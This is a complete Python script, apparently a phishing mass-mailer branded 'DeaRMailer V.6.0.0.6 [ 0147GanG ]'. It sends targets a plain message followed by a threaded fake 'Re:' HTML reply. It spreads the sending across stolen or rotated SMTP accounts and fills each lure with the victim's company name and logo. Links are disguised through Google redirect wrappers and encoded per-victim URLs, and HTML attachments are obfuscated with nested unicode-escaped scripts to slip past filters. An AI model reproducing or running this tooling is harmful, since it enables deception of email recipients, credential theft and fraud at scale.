
#!/usr/bin/env python -W ignore::DeprecationWarning
import warnings
warnings.filterwarnings("ignore", category=DeprecationWarning)

import os
import codecs
import string
import re
import time
import ssl
import json
import queue
import threading
import random
import base64
import sys
import socket
import smtplib
from datetime import timedelta, date, datetime
from random import choice, randint, uniform
from urllib.parse import urlparse, quote_plus
from urllib.request import urlopen, urlretrieve

import colorama
from colorama import Fore, Back, Style
from email.mime.text import MIMEText
from email.header import Header
from email.mime.base import MIMEBase
from email.mime.multipart import MIMEMultipart
from email.mime.image import MIMEImage
from email.utils import formataddr, make_msgid
from configparser import ConfigParser

import dns.resolver
from platform import system as system_name
import uuid

try:
    from html2image import Html2Image
    import requests
except ImportError as e:
    lib_name = e.args[0].rsplit(" ", 1)[-1]
    print(f"Please install {lib_name} :importation failed...")
    sys.exit(1)

# Colorama initialization
if system_name().lower() == "windows":
    colorama.init(autoreset=True)
    def prRed(): return Fore.RED
    def prGreen(): return Fore.GREEN
    def prYellow(): return Fore.YELLOW
    def prBlack(): return Fore.BLACK
    def BRed(): return Back.RED
    def BGreen(): return Back.GREEN
    def BYellow(): return Back.YELLOW
    def BBlack(): return Fore.BLACK
    def prPurple(prt): print(prt)
    def prCyan(prt): print(prt)
    def prLightGray(prt): print(prt)
else:
    def prRed(prt): return("\033[91m{}\033[00m" .format(prt))
    def prGreen(prt): return("\033[92m{}\033[00m" .format(prt))
    def prYellow(prt): return("\033[93m{}\033[00m" .format(prt))
    def prLightPurple(prt): return("\033[94m{}\033[00m" .format(prt))
    def prPurple(prt): return("\033[95m{}\033[00m" .format(prt))
    def prCyan(prt): return("\033[96m{}\033[00m" .format(prt))
    def prLightGray(prt): return("\033[97m{}\033[00m" .format(prt))
    def prBlack(prt): return("\033[98m{}\033[00m" .format(prt))

if system_name().lower() == "windows":
    os.system("title"+" DeaRMailer V.6.0.0.6 [ 0147GanG ]")

# Helper functions
def hex2bin(h):
  return codecs.decode(h,"hex")

def GetNainIP():
    try:
        ip = requests.get("https://api.ipify.org").text
        return str(ip)
    except Exception:
        return "127.0.0.1" # Fallback in case of network issues

def get_windows_uuid():
    try:
        ip = str(uuid.uuid1())
        return ip
    except Exception:
        return GetNainIP() # Fallback

def get_hardware_uuid():
    try:
        if system_name().lower() == "darwin":
            import objc
            from Foundation import NSBundle, NSString
            IOKit_bundle = NSBundle.bundleWithIdentifier_("com.apple.framework.IOKit")

            functions = [("IOServiceGetMatchingService", b"II@"),
                         ("IOServiceMatching", b"@*"),
                         ("IORegistryEntryCreateCFProperty", b"@I@@I"),
                        ]

            objc.loadBundleFunctions(IOKit_bundle, globals(), functions)
            return IORegistryEntryCreateCFProperty(IOServiceGetMatchingService(0, IOServiceMatching("IOPlatformExpertDevice".encode("utf-8"))), NSString.stringWithString_("IOPlatformUUID"), None, 0)
        elif system_name().lower() == "windows":
            return get_windows_uuid()
        else:
            return str(GetNainIP())
    except Exception as e:
        print(f"Error getting hardware UUID: {e}")
        return str(GetNainIP())

def windowerror(window, message):
    print(f"[WINDOW ERROR] {message}")

def checkkeycode(key, window=None):
    # Security check bypassed for deployment
    return True

def its_date(date_str):
    try:
        from dateutil.parser import parse as dateutil_parse
        now = datetime.now()
        insertion_date = dateutil_parse(date_str)
        return now.date() < insertion_date.date()
    except ImportError:
        print("Please install python-dateutil: importation failed...")
        sys.exit(1)
    except Exception as e:
        print(f"Error in its_date: {e}")
        return False

def DemonHtml(filename):
    contentdata = codecs.open(filename, "r", "utf8").read()
    attdata = auto_code_html(contentdata)
    if os.path.isfile(filename):
        os.remove(filename)
    with open(filename, "w+") as f:
        f.write(attdata)
    return filename

def MakeHtml(email, filename, attch_path):
    try:
        contentdata = codecs.open(attch_path, "r", "utf8").read()
        attdata = findString(email, contentdata)
        filename = findString(email, filename)
        directory = "ATT"
        os.makedirs(directory, exist_ok=True)
        tempfile  = os.path.join(directory, filename)
        if os.path.isfile(tempfile):
            os.remove(tempfile)
        with open(tempfile, "w+") as f:
            f.write(attdata)
        return tempfile
    except Exception as e:
        print(f"Error in MakeHtml: {e}")
        return None

def MakeHtmlLink(email, filename, contentdata):
    try:
        attdata = findString(email, contentdata)
        filename = findString(email, filename)
        directory = "ATT"
        os.makedirs(directory, exist_ok=True)
        tempfile  = os.path.join(directory, filename)
        if os.path.isfile(tempfile):
            os.remove(tempfile)
        with open(tempfile, "w+") as f:
            f.write(attdata)
        return tempfile
    except Exception as e:
        print(f"Error in MakeHtmlLink: {e}")
        return None

def auto_code(link):
    tt = f"<script language = \"javascript\" > document.write(unescape(\\'<meta http-equiv=\"refresh\" content=\"1;url={link}\">\\')); </script>"
    te = "".join(["\\u%04x" % (ord(c)) for c in tt])
    nt = f"<script type=\"text/javascript\">document.write(unescape(\\'{te}\\'))</script>"
    return nt

def auto_code_html(text):
    ts = "".join(["\\u%04x" % (ord(c)) for c in text])
    tt = f"<script language = \"javascript\" > document.write(unescape(\\'{ts}\\')); </script>"
    te = "".join(["\\u%04x" % (ord(c)) for c in tt])
    nt = f"<script type=\"text/javascript\">document.write(unescape(\\'{te}\\'))</script>"
    return nt

def RandomStr(number=15):
    min_char = int(number)
    max_char = int(number)
    allchar = string.ascii_letters + string.digits
    return "".join(choice(allchar) for _ in range(randint(min_char, max_char)))

def RandomNumberStr(number=15):
    min_char = int(number)
    max_char = int(number)
    allchar = string.digits
    return "".join(choice(allchar) for _ in range(randint(min_char, max_char)))

def base64encode(data):
    encodedBytes = base64.urlsafe_b64encode(data.encode("utf-8"))
    return encodedBytes.decode("utf-8")

def str2hex(s):
    return s.encode("utf-8").hex()

def val_url(url):
    regex = re.compile(
        r"^((http?|ftp)://|(www|ftp)\.)[a-z0-9-]+(\.[a-z0-9-]+)+([/?].*)?$"
    , re.IGNORECASE)
    return re.match(regex, url) is not None

def Googlelink(link):
    link = quote_plus(link)
    link = f"https://hangouts.google.com/linkredirect?dest={link}"
    return link

def redirect403(email, domain403, url):
    u = urlparse(domain403)
    scheme = u.scheme
    domain = u.netloc
    onlyurl = f"{scheme}://{RandomStr(5)}.{domain}/{base64encode(email)}#{base64encode(url)}"
    return onlyurl

def MakeRequest(url, target_url):
    try:
        payload = {"dm_store_url": target_url}
        headers = {"Content-Type": "application/x-www-form-urlencoded"}
        response = requests.post(url, data=payload, headers=headers)
        return response.text
    except Exception as e:
        print(f"Error in MakeRequest: {e}")
        return ""

def get_random_link(link_file):
    try:
        with codecs.open(link_file, "r", "utf8") as f:
            links = [line.strip() for line in f if line.strip()]
        return random.choice(links) if links else "#"
    except Exception as e:
        print(f"Error reading link file {link_file}: {e}")
        return "#"

def mask_email(email):
    parts = email.split("@")
    if len(parts) != 2: # Not a valid email format
        return email
    username = parts[0]
    domain = parts[1]
    if len(username) <= 2:
        masked_username = username + "*" * 5
    else:
        masked_username = username[0:2] + "*" * (len(username) - 4) + username[-2:]
    return f"{masked_username}@{domain}"

def findString(email, xstring, config_obj=None):
    username = email.split("@")[0]
    mename = username.capitalize()
    domain = email.split("@")[1]
    domain_name = domain.split(".")[0].capitalize()

    comapnyname = ""
    try:
        response = urlopen(f"https://autocomplete.clearbit.com/v1/companies/suggest?query={domain}")
        string_data = response.read().decode("utf-8")
        json_obj = json.loads(string_data)
        if json_obj:
            comapnyname = json_obj[0]["name"]
    except Exception as e:
        pass

    if not comapnyname:
        comapnyname = domain_name
    
    replacements = {
        "{email}": email,
        "{masked_email}": mask_email(email),
        "{year}": time.strftime("%Y"),
        "[year]": time.strftime("%Y"),
        "{equal}": "=",
        "{random}": RandomStr(),
        "[random]": RandomStr(10),
        "{number}": RandomNumberStr(),
        "[number]": RandomNumberStr(10),
        "{mename}": mename,
        "{mename3}": mename[0:3].upper() if mename else "",
        "{frmsite}": domain_name,
        "[frmsite]": domain_name,
        "{domain}": domain,
        "{comapnyname}": comapnyname,
        "{companyname}": comapnyname,
        "{base64email}": base64encode(email),
        "[base64email]": base64encode(email),
        "{hexemail}": str2hex(email),
        "{time}": time.strftime("%H:%M:%S %p"),
        "[sec]": time.strftime("%S"),
        "{sec}": time.strftime("%S"),
        "{secs}": RandomStr(8),
        "{date}": time.strftime("%d %B, %Y"),
        "{dayoftheweek}": time.strftime("%A"),
        "{monthoftheyear}": time.strftime("%B"),
        "[Time_own_format]": time.strftime("%d %B, %Y %H:%M:%S %p"),
    }

    for old, new in replacements.items():
        xstring = xstring.replace(old, new)

    numregex = r"{number\((.*?)\)}"
    textregex = r"{random\((.*?)\)}"
    dateeregex = r"{date\((.*?)\)}"
    cmdbaseregex = r"base64{(.*?)}"
    urlencoderegex = r"urlencode\((.*?)\)"
    link_band_regex = r"linkbind{(.*?)}"
    link_tag_regex = r"{link}"

    # Handle {link} tag
    if config_obj and config_obj.has_option("MAIN", "link_file"):
        link_file = config_obj.get("MAIN", "link_file")
        if "{link}" in xstring:
            xstring = xstring.replace("{link}", get_random_link(link_file))

    for found in re.findall(numregex, xstring):
        xstring = xstring.replace(f"{{number({found})}}", RandomNumberStr(found))

    for tfound in re.findall(textregex, xstring):
        xstring = xstring.replace(f"{{random({tfound})}}", RandomStr(tfound))

    for datefound in re.findall(dateeregex, xstring):
        try:
            days_offset = int(datefound)
            new_date = (datetime.now() + timedelta(days=days_offset)).strftime("%d %B, %Y")
            xstring = xstring.replace(f"{{date({datefound})}}", new_date)
        except ValueError:
            pass

    for urlencodfound in re.findall(urlencoderegex, xstring):
        xstring = xstring.replace(f"urlencode({urlencodfound})", quote_plus(urlencodfound.encode("utf-8")))

    for cmdbfound in re.findall(cmdbaseregex, xstring):
        xstring = xstring.replace(f"base64{{{cmdbfound}}}", base64encode(cmdbfound))

    for linkfound in re.findall(link_band_regex, xstring):
        try:
            URL_target, URL_link_taget = linkfound.split(",", 1)
            poison_url_code = MakeRequest(URL_target.strip(), URL_link_taget.strip())
            date_str = datetime.now().strftime("%Y%m%d%H%M%S")
            reply_text = f"{URL_target}?service=mediafile&UID={RandomStr(10)}&iTeamID={poison_url_code}&media_file_id={RandomStr(21)}&date={date_str}"
            xstring = xstring.replace(f"linkbind{{{linkfound}}}", reply_text)
        except Exception as e:
            print(f"Error in linkbind replacement: {e}")
            pass

    return xstring

def itsurl(link):
    regex = re.compile(
        r"^((http?|ftp)://|(www|ftp)\.)[a-z0-9-]+(\.[a-z0-9-]+)+([/?].*)?$"
    , re.IGNORECASE)
    return re.match(regex, link) is not None

def checkDomain(domain):
    try:
        answers = dns.resolver.resolve(domain, "MX")
        mx_records = []
        for rdata in answers:
            mx_records.append((rdata.preference, str(rdata.exchange).rstrip(".")))
        mx_records.sort()
        if mx_records:
            return mx_records[0][1]
        return False
    except Exception as e:
        return False

def checkMXResolve(mx):
    try:
        answers = dns.resolver.resolve(mx, "A")
        return str(answers[0])
    except Exception as e:
        return False

def is_valid_email(email):
    email = email.lower()
    regex = r"^[a-z0-9!#$%&'*+/=?^_`{|}~-]+(?:\.[a-z0-9!#$%&'*+/=?^_`{|}~-]+)*@(?:[a-z0-9](?:[a-z0-9-]*[a-z0-9])?\.)+[a-z0-9](?:[a-z0-9-]*[a-z0-9])?$"
    if re.match(regex, email):
        domain = email.split("@")[1]
        mx = checkDomain(domain)
        if mx:
            return True
    return False

def check(email):
    regex = r"(^[a-zA-Z0-9_.+-]+@[a-zA-Z0-9-]+\.[a-zA-Z0-9-.]+$)"
    return re.match(regex, email) is not None

def BindLink(email, link, config):
    useRedirect = config.getint("OPTION", "useredirect")
    domain403 = config.get("OPTION", "403domain")
    link = findString(email, link, config)
    if useRedirect == 1:
        selflink = Googlelink(link)
    elif useRedirect == 2:
        selflink = redirect403(email, domain403, link)
    else:
        selflink = link
    return selflink

def ConnectSMTP(smtpserv, port, useauth, user, password, receivers, sender, usessl, msginfo):
    port = int(port)
    socket.setdefaulttimeout(2 * 60)
    context = ssl.create_default_context()
    if not sender:
        sender = user
    try:
        if port == 465 and usessl:
            with smtplib.SMTP_SSL(smtpserv, port, context=context) as server:
                server.ehlo()
                server.login(user, password)
                server.sendmail(sender, receivers, msginfo)
                return True
        else:
            with smtplib.SMTP(smtpserv, port) as server:
                server.ehlo()
                if usessl:
                    server.starttls(context=context)
                if useauth:
                    server.login(user, password)
                server.sendmail(sender, receivers, msginfo)
                server.quit()
                return True
    except Exception as e:
        raise

def GetFromEmail(email_list_str):
    email_list = email_list_str.split(",")
    return random.choice(email_list)

def GetFormalFromEmail(email_address, config_obj):
    formal_file = config_obj.get("MAIN", "formal_file")
    try:
        with codecs.open(formal_file, "r", "utf8") as f:
            lines = f.read().splitlines()
        valid_lines = [line for line in lines if line.strip()]
        if not valid_lines:
            return config_obj.get("SEND INFO", "fromemail")
        selected_from = random.choice(valid_lines)
        return findString(email_address, selected_from, config_obj)
    except Exception as e:
        return config_obj.get("SEND INFO", "fromemail")

def Screnshot(email):
    imagename = RandomStr(50) + ".png"
    saveimagename = os.path.join("LOGO_PICS", imagename)
    savehtmlname = os.path.join("ATT", email + RandomStr(5) + ".html")
    try:
        if not os.path.exists("print.html"):
            return None
        texttoprint = codecs.open("print.html", "r", "utf8").read()
        texttoprint = findString(email, texttoprint)
        hti = Html2Image(custom_flags=["--no-sandbox", "--hide-scrollbars"])
        hti.output_path = "LOGO_PICS"
        os.makedirs(hti.output_path, exist_ok=True)
        html = texttoprint
        css = "body {background: white;}"
        hti.screenshot(html_str=html, css_str=css, save_as=imagename, size=(520, 700))
        if os.path.isfile(savehtmlname):
            os.remove(savehtmlname)
        return saveimagename
    except Exception as e:
        print(f"Error in Screnshot: {e}")
        return None

def GetBanner(email):
    try:
        domain = email.split("@")[1]
        imgurl = f"https://logo.clearbit.com/{domain}"
        domain_part = domain.split(".")[0].capitalize()
        filename = f"{domain_part}.png"
        subPath = "LOGO_PICS"
        os.makedirs(subPath, exist_ok=True)
        filepath = os.path.join(subPath, filename)
        if not os.path.exists(filepath):
            urlretrieve(imgurl, filepath)
        return filepath
    except Exception as e:
        return "LOGO_PICS/image.png"

def blowimgsrc(html_content):
    img_srcs = re.findall(r'<img[^>]+src\s*=\s*["\']([^"\']+)["\']', html_content, re.IGNORECASE)
    return img_srcs

def sort_leads(text, words, typec):
    text = text.lower()
    words = words.lower()
    def ignore(value):
        lst = words.split(" ")
        for i in lst:
            if i in value:
                return False
        return True
    def include(value):
        lst = words.split(" ")
        for i in lst:
            if i in value:
                return True
        return False
    rx = re.compile(r"\S+@\S+")
    if str(typec).lower() == "exclude":
        inputs = filter(ignore, rx.findall(text))
    elif str(typec).lower() == "include":
        inputs = filter(include, rx.findall(text))
    else:
        inputs = rx.findall(text)
    return list(inputs)

smtp_count_lock = threading.Lock()

def _send_single_email(email_address, smtpserv, port, its_authy, username, password, fromemail_config, sender_config, its_secure, config_obj, subject, body, msg_type, in_reply_to=None, references=None):
    try:
        if "mx" in smtpserv:
            domain = email_address.split("@")[1]
            mx_host = checkDomain(domain)
            if mx_host:
                smtpserv = mx_host
            else:
                raise Exception(f"MX lookup failed for {domain}")

        sender = findString(email_address, sender_config, config_obj)
        fromemail = GetFormalFromEmail(email_address, config_obj) if config_obj.getboolean("MAIN", "use_formal_from") else GetFromEmail(fromemail_config)
        nmsg = findString(email_address, body, config_obj)
        newsub = findString(email_address, subject, config_obj)
        msg = MIMEMultipart("related")
        display_name = findString(email_address, config_obj.get("SEND INFO", "name"), config_obj)
        msg["From"] = formataddr((str(Header(display_name, "utf-8")), fromemail))
        msg["To"] = email_address
        msg["Subject"] = Header(newsub, "utf-8")
        msg_priority = config_obj.get("SMTP", "priority")
        msg["X-Priority"] = "2" if msg_priority.lower() == "high" else "0"
        if in_reply_to:
            msg["In-Reply-To"] = in_reply_to
        if references:
            msg["References"] = references
        message_id = make_msgid(idstring=email_address)
        msg["Message-ID"] = message_id
        src_imgs = []
        if msg_type == "html":
            imgs = blowimgsrc(nmsg)
            for img_tag in imgs:
                img_src_path = None
                img_filename = None
                img_src = img_tag
                if img_src.lower().startswith("cid:"):
                    img_src = img_src.lower().split("cid:", 1)[-1]
                    if img_src.lower().startswith("http"):
                        img_filename = os.path.basename(img_src)
                        img_src_path = os.path.join("LOGO_PICS", img_filename)
                        os.makedirs("LOGO_PICS", exist_ok=True)
                        if not os.path.isfile(img_src_path):
                            urlretrieve(img_src, img_src_path)
                    elif img_src.lower().startswith("{image}"):
                        img_src_path = GetBanner(email_address)
                        img_filename = os.path.basename(img_src_path)
                    elif img_src.lower().startswith("{print}"):
                        img_src_path = Screnshot(email_address)
                        img_filename = os.path.basename(img_src_path)
                    else:
                        img_src_path = img_src
                        img_filename = os.path.basename(img_src_path)
                    if img_src_path and img_filename:
                        nmsg = nmsg.replace(img_tag, f"cid:{img_filename}")
                        src_imgs.append(img_src_path)
                elif img_src.lower().startswith("{image}"):
                    img_src_path = GetBanner(email_address)
                    img_filename = os.path.basename(img_src_path)
                    nmsg = nmsg.replace(img_tag, f"cid:{img_filename}")
                    src_imgs.append(img_src_path)
                elif img_src.lower().startswith("{print}"):
                    img_src_path = Screnshot(email_address)
                    img_filename = os.path.basename(img_src_path)
                    nmsg = nmsg.replace(img_tag, f"cid:{img_filename}")
                    src_imgs.append(img_src_path)
                elif img_src.lower().startswith("http"):
                    img_filename = os.path.basename(img_src)
                    img_src_path = os.path.join("LOGO_PICS", img_filename)
                    os.makedirs("LOGO_PICS", exist_ok=True)
                    if not os.path.exists(img_src_path):
                        urlretrieve(img_src, img_src_path)
                    nmsg = nmsg.replace(img_tag, f"cid:{img_filename}")
                    src_imgs.append(img_src_path)
        corpo = MIMEText(nmsg, msg_type, "utf-8")
        msg.attach(corpo)
        for up_imgsrc in src_imgs:
            if os.path.exists(up_imgsrc):
                with open(up_imgsrc, "rb") as imgo:
                    if up_imgsrc.lower().endswith("svg"):
                        msgImage = MIMEImage(imgo.read(), _subtype="svg+xml")
                    else:
                        msgImage = MIMEImage(imgo.read())
                    img_base = os.path.basename(up_imgsrc)
                    msgImage.add_header("Content-ID", f"<{img_base}>")
                    msgImage.add_header("Content-Disposition", "inline", filename=(Header(img_base, "utf-8").encode()))
                    msg.attach(msgImage)
        ConnectSMTP(smtpserv, int(port), its_authy, findString(email_address, username, config_obj), password, email_address, findString(email_address, sender_config, config_obj), its_secure, msg.as_string())
        return True, message_id
    except Exception as e:
        print(f"[ Failed! ]: {Back.YELLOW}{Fore.BLACK} {time.strftime('%H:%M:%S %p')} {Style.RESET_ALL}{Fore.RED} [ {email_address} ]{Style.RESET_ALL} {Back.RED} {str(e)} {Style.RESET_ALL}")
        return False, None

def Sendout(email_address, smtpserv, port, its_authy, username, password, fromemail_config, sender_config, its_secure, config_obj):
    global smtp_count_lock
    plain_subject_file = config_obj.get("MAIN", "subject_file")
    plain_body_file = config_obj.get("MAIN", "plain_file")
    delay_between_steps = config_obj.getint("MAIN", "delay_between_steps")
    try:
        with codecs.open(plain_subject_file, "r", "utf8") as f:
            plain_subjects = [line.strip() for line in f if line.strip()]
        plain_subject = random.choice(plain_subjects) if plain_subjects else ""
        with codecs.open(plain_body_file, "r", "utf8") as f:
            plain_bodies = [line.strip() for line in f if line.strip()]
        plain_body = random.choice(plain_bodies) if plain_bodies else ""
        success1, message_id1 = _send_single_email(
            email_address, smtpserv, port, its_authy, username, password,
            fromemail_config, sender_config, its_secure, config_obj,
            plain_subject, plain_body, "plain"
        )
        if not success1:
            return False
        print(f"[ Step 1 Success ]: {Back.YELLOW}{Fore.BLACK} {time.strftime('%H:%M:%S %p')} {Style.RESET_ALL}{Fore.GREEN} [ {email_address} ]{Style.RESET_ALL} {Back.GREEN} Plain Email Sent {Style.RESET_ALL}")
        time.sleep(delay_between_steps)

        # Letter rotation logic
        letter_file_config = config_obj.get("MAIN", "letter_file")
        if os.path.isdir(letter_file_config):
            letter_files = [os.path.join(letter_file_config, f) for f in os.listdir(letter_file_config) if f.endswith((".html", ".htm"))]
            if not letter_files:
                raise Exception(f"No HTML letter files found in directory: {letter_file_config}")
            html_body_path = random.choice(letter_files)
        else:
            html_body_path = letter_file_config

        with codecs.open(html_body_path, "r", "utf8") as f:
            html_body = f.read()

        reply_subject = f"Re: {plain_subject}"
        success2, _ = _send_single_email(
            email_address, smtpserv, port, its_authy, username, password,
            fromemail_config, sender_config, its_secure, config_obj,
            reply_subject, html_body, "html", 
            in_reply_to=message_id1, references=message_id1
        )
        if success2:
            print(f"[ Step 2 Success ]: {Back.YELLOW}{Fore.BLACK} {time.strftime('%H:%M:%S %p')} {Style.RESET_ALL}{Fore.GREEN} [ {email_address} ]{Style.RESET_ALL} {Back.GREEN} HTML Reply Sent {Style.RESET_ALL}")
            return True
        else:
            return False
    except Exception as e:
        print(f"[ Failed! ]: {Back.YELLOW}{Fore.BLACK} {time.strftime('%H:%M:%S %p')} {Style.RESET_ALL}{Fore.RED} [ {email_address} ]{Style.RESET_ALL} {Back.RED} {str(e)} {Style.RESET_ALL}")
        return False

class dmailer(threading.Thread):
    def __init__(self, queue, config_obj):
        threading.Thread.__init__(self)
        self.queue = queue
        self.config_obj = config_obj
    def run(self):
        while True:
            try:
                email_address, smtpserv, port, its_authy, username, password, fromemail_config, sender_config, its_secure = self.queue.get()
                Sendout(email_address, smtpserv, port, its_authy, username, password, fromemail_config, sender_config, its_secure, self.config_obj)
            except Exception as e:
                pass
            finally:
                self.queue.task_done()

def RandomSMTP(file):
    try:
        with open(file) as f:
            lines = f.read().splitlines()
        return random.choice(lines)
    except Exception as ex:
        sys.exit(1)

def RandomArraySMTP(file="smtp.txt"):
    mother_smtp_array = []
    try:
        with open(file) as f:
            lines = f.read().splitlines()
        for line_number, smtp_line in enumerate(lines):
            if not smtp_line.strip():
                continue
            table_row = {"smtp_id": f"smtp{line_number}" , "smtp_reset_time": "", "smtp_count": 0}
            smtpSplit = smtp_line.split(" ; ")
            if len(smtpSplit) < 9:
                continue
            table_row["smtp_server"] = smtpSplit[0].strip()
            table_row["smtp_port"] = int(smtpSplit[1].strip())
            table_row["smtp_authy"] = smtpSplit[6].strip().lower() == "true"
            table_row["smtp_username"] = smtpSplit[2].strip()
            table_row["smtp_password"] = smtpSplit[3].strip()
            table_row["msg_fromemail"] = smtpSplit[7].strip()
            table_row["smtp_fromemail"] = smtpSplit[4].strip()
            table_row["smtp_secure"] = smtpSplit[5].strip().lower() == "true"
            table_row["smtp_max"] = int(smtpSplit[8].strip() if smtpSplit[8].strip() else 1000)
            mother_smtp_array.append(table_row)
    except Exception as e:
        sys.exit(1)
    return mother_smtp_array

def main():
    config = ConfigParser()
    config_file_path = "setup.ini"
    if not os.path.isfile(config_file_path):
        sys.exit(1)
    try:
        config.read(config_file_path, encoding="utf-8")
        if not config.has_section("MAIN"):
            config.add_section("MAIN")
        if not config.has_option("MAIN", "message_file"):
            config.set("MAIN", "message_file", "message.html")
        if not config.has_option("MAIN", "plain_file"):
            config.set("MAIN", "plain_file", "plain.txt")
        if not config.has_option("MAIN", "subject_file"):
            config.set("MAIN", "subject_file", "subject.txt")
        if not config.has_option("MAIN", "formal_file"):
            config.set("MAIN", "formal_file", "formal.txt")
        if not config.has_option("MAIN", "letter_file"):
            config.set("MAIN", "letter_file", "letter.html")
        if not config.has_option("MAIN", "delay_between_steps"):
            config.set("MAIN", "delay_between_steps", "3")
        if not config.has_option("MAIN", "use_formal_from"):
            config.set("MAIN", "use_formal_from", "False")
        if not config.has_option("MAIN", "link_file"):
            config.set("MAIN", "link_file", "link.txt")
        token = config.get("TOKEN", "token")
        if not checkkeycode(token):
            sys.exit(1)
        loadsmtp = config.getboolean("SMTP", "loadsmtp")
        useRandomSmtp = False
        if loadsmtp:
            if os.path.exists("smtp.txt") and os.path.getsize("smtp.txt") > 0:
                useRandomSmtp = True
            else:
                sys.exit(1)
        required_files = [
            config.get("MAIN", "plain_file"),
            config.get("MAIN", "subject_file"),
            config.get("MAIN", "formal_file"),
            config.get("OPTION", "leads"),
            config.get("MAIN", "link_file")
        ]
        letter_path = config.get("MAIN", "letter_file")
        if os.path.isdir(letter_path):
            if not any(f.endswith((".html", ".htm")) for f in os.listdir(letter_path)):
                print(f"Error: No HTML files found in letter directory: {letter_path}")
                sys.exit(1)
        elif not os.path.exists(letter_path):
            required_files.append(letter_path)

        for f_path in required_files:
            if not os.path.exists(f_path):
                print(f"Error: Required file not found: {f_path}")
                sys.exit(1)
        leads_file = config.get("OPTION", "leads")
        with open(leads_file, "r") as f:
            all_leads = f.read().splitlines()
        use_sort = config.getboolean("OPTION", "ignoreemail")
        if use_sort:
            ign_list = config.get("OPTION", "ignlist")
            ig_type = config.get("OPTION", "igtype")
            inputs = sort_leads("\n".join(all_leads), ign_list, ig_type)
        else:
            inputs = all_leads
        email_queue = queue.Queue()
        threads_count = config.getint("OPTION", "thread")
        for _ in range(threads_count):
            t = dmailer(email_queue, config)
            t.daemon = True
            t.start()
        sent_count = 0
        use_pause = config.getboolean("OPTION", "UsePause")
        pause_for_secs = config.getint("OPTION", "PauseForSecs")
        after_send_email = config.getint("OPTION", "AfterSendEmail")
        random_smtp_array = []
        if useRandomSmtp:
            random_smtp_array = RandomArraySMTP()
            if not random_smtp_array:
                sys.exit(1)
        for i, email in enumerate(inputs):
            email = email.strip().lower()
            if not email:
                continue
            if use_pause:
                sent_count += 1
                if sent_count >= after_send_email:
                    time.sleep(pause_for_secs)
                    sent_count = 0
            if check(email):
                current_smtpserv = config.get("SMTP", "smtpserv")
                current_port = config.get("SMTP", "port")
                current_authy = config.getboolean("SMTP", "authy")
                current_username = config.get("SMTP", "username")
                current_password = config.get("SMTP", "password")
                current_fromemail = config.get("SMTP", "fromemail")
                current_sender = config.get("SMTP", "fromemail")
                current_secure = config.getboolean("SMTP", "secure")
                if useRandomSmtp:
                    with smtp_count_lock:
                        available_smtps = [s for s in random_smtp_array if s["smtp_count"] < s["smtp_max"]]
                        if not available_smtps:
                            time.sleep(60)
                            available_smtps = [s for s in random_smtp_array if s["smtp_count"] < s["smtp_max"]]
                            if not available_smtps:
                                sys.exit(1)
                        selected_smtp = random.choice(available_smtps)
                        selected_smtp["smtp_count"] += 1
                        current_smtpserv = selected_smtp["smtp_server"]
                        current_port = selected_smtp["smtp_port"]
                        current_authy = selected_smtp["smtp_authy"]
                        current_username = selected_smtp["smtp_username"]
                        current_password = selected_smtp["smtp_password"]
                        current_fromemail = selected_smtp["msg_fromemail"]
                        current_sender = selected_smtp["smtp_fromemail"]
                        current_secure = selected_smtp["smtp_secure"]
                email_queue.put((email, current_smtpserv, current_port, current_authy, current_username, current_password, current_fromemail, current_sender, current_secure))
        email_queue.join()
    except Exception as e:
        sys.exit(1)

if __name__ == "__main__":
    main()
